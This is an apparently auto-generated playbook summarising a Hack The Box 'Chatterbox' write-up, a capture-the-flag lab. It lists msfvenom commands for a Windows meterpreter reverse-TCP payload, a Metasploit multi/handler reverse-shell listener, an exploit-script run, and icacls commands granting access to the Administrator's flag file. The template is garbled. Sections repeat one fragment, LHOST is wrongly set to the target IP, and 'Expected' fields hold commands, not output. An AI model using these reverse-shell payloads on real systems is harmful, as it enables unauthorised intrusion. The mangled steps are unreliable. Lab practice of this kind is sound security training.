# chadporter1 chatterbox

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E03BE76A1B4E54CD`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Chatterbox/chadporter1-chatterbox.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Chatterbox/chadporter1-chatterbox.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Copy results to chatterbox_exploit.py and set RHOST Update RHOST in chatterbox_exploit.py

## Concept

Copy results to chatterbox_exploit.py and set RHOST Update RHOST in chatterbox_exploit.py

## Objective

Reproduce the documented solution for chadporter1 chatterbox and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
msfvenom -a x86 --platform Windows -p windows/meterpreter/reverse_tcp LHOST={target_ip} LPORT=4444 CMD=calc.exe -e x86/unicode_mixed -b '\x00\x80\x81\x82\x83\x84\x85\x86\x87\x88\x89\x8a\x8b\x8c\x8d\x8e\x8f\x90\x91\x92\x93\x94\x95\x96\x97\x98\x99\x9a\x9b\x9c\x9d\x9e\x9f\xa0\xa1\xa2\xa3\xa4\xa5\xa6\xa7\xa8\xa9\xaa\xab\xac\xad\xae\xaf\xb0\xb1\xb2\xb3\xb4\xb5\xb6\xb7\xb8\xb9\xba\xbb\xbc\xbd\xbe\xbf\xc0\xc1\xc2\xc3\xc4\xc5\xc6\xc7\xc8\xc9\xca\xcb\xcc\xcd\xce\xcf\xd0\xd1\xd2\xd3\xd4\xd5\xd6\xd7\xd8\xd9\xda\xdb\xdc\xdd\xde\xdf\xe0\xe1\xe2\xe3\xe4\xe5\xe6\xe7\xe8\xe9\xea\xeb\xec\xed\xee\xef\xf0\xf1\xf2\xf3\xf4\xf5\xf6\xf7\xf8\xf9\xfa\xfb\xfc\xfd\xfe\xff' BufferRegister=EAX -f python

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** service postgresql start
msfconsole

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
use multi/handler
set payload windows/shell/reverse_tcp
set LHOST {target_ip}
set LPORT 4444
exploit

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
python chatterbox_exploit.py
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** more C:\Users\Alfred\Desktop\user.txt
icacls C:\Users\Administrator\Desktop\root.txt /grant Alfred:(GR)
more C:\Users\Administrator\Desktop\root.txt

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Chatterbox/chadporter1-chatterbox.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Chatterbox/chadporter1-chatterbox.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
